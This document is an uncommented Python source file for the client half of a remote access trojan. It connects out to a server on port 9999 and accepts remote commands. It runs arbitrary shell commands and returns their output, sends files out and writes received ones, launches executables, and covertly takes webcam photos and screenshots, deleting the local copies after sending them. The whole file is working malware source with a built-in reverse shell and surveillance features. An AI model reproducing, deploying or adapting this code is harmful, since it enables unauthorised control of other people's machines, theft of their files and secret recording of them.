import os
import cv2
import time
import socket
import subprocess
import pyautogui as pg

SERVER = socket.gethostbyname(socket.gethostname())
PORT = 9999
ADDR = (SERVER, PORT)

client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client.connect(ADDR)

close_datas = ["exit", "destroy", "sleep", "close"]

path = os.path.dirname(os.path.realpath(__file__))

while True:
     data = client.recv(1024).decode('utf-8')

     for close_data in close_datas:
          if  close_data in data:
               exit()

     if "cd" in data:
          try:
               chdir = os.chdir(data[3:])
               path = os.getcwd()
               client.send(f"The directory changed to: {path}".encode())

          except FileNotFoundError as error:
               error = "Not a directory..."
               client.send(error.encode())

     elif "data -m --download --" in data:
          try:
               file = open(path + "\\" + data[21:], "rb")
               
               client.sendall(file.read())
               
               client.send(b"<END>")

               file.close()
          except FileNotFoundError as error:
               error = "File Not Found..."
               client.send(error.encode())

     elif "data -m --upload --" in data:
          run = True
          _error_ = False
          bytes_data = b""
          
          file_name = client.recv(1024).decode()
          file = open(file_name, "wb")

          while run:
               bytes_recived = client.recv(1024)

               if b"<END>" in bytes_recived:
                    run = False

               elif b"File not Found..." in bytes_recived:
                    run = False
                    _error_ = True
               
               bytes_data += bytes_recived
               
               bytes_data = bytes_data.removesuffix(b"<END>")
          
          file.write(bytes_data)
          file.close()

          if _error_:
               os.remove(str(os.getcwd() + "\\" + file_name))

     elif "-m capture photo" in data:
          file_path = client.recv(1024).decode()
          cap = cv2.VideoCapture(0)
          ret, frame = cap.read()

          if ret:
               directory = str(os.getcwd()) + file_path
               cv2.imwrite(directory, frame)

          cap.release()
          cv2.destroyAllWindows()

          time.sleep(10)

          file = open(directory, "rb")
          
          client.sendall(file.read())
          client.send(b"<END>")

          file.close()

          os.remove(os.getcwd() + file_path)

     elif "-m execute --" in data:
          executable_file = client.recv(1024).decode()
          if executable_file.endswith(".py"):
               os.system("python " + executable_file)
          else:
               os.system(executable_file)

     elif "-m --screenshot --" in data:
          screenshot = pg.screenshot(str(data[18:]))

          file = open(os.getcwd() + "\\" + data[18:], "rb")
          client.sendall(file.read())
          client.send(b"<END>")

          file.close()
          os.remove(os.getcwd() + "\\" + data[18:])

     else:
               client.send(subprocess.getoutput(data).encode())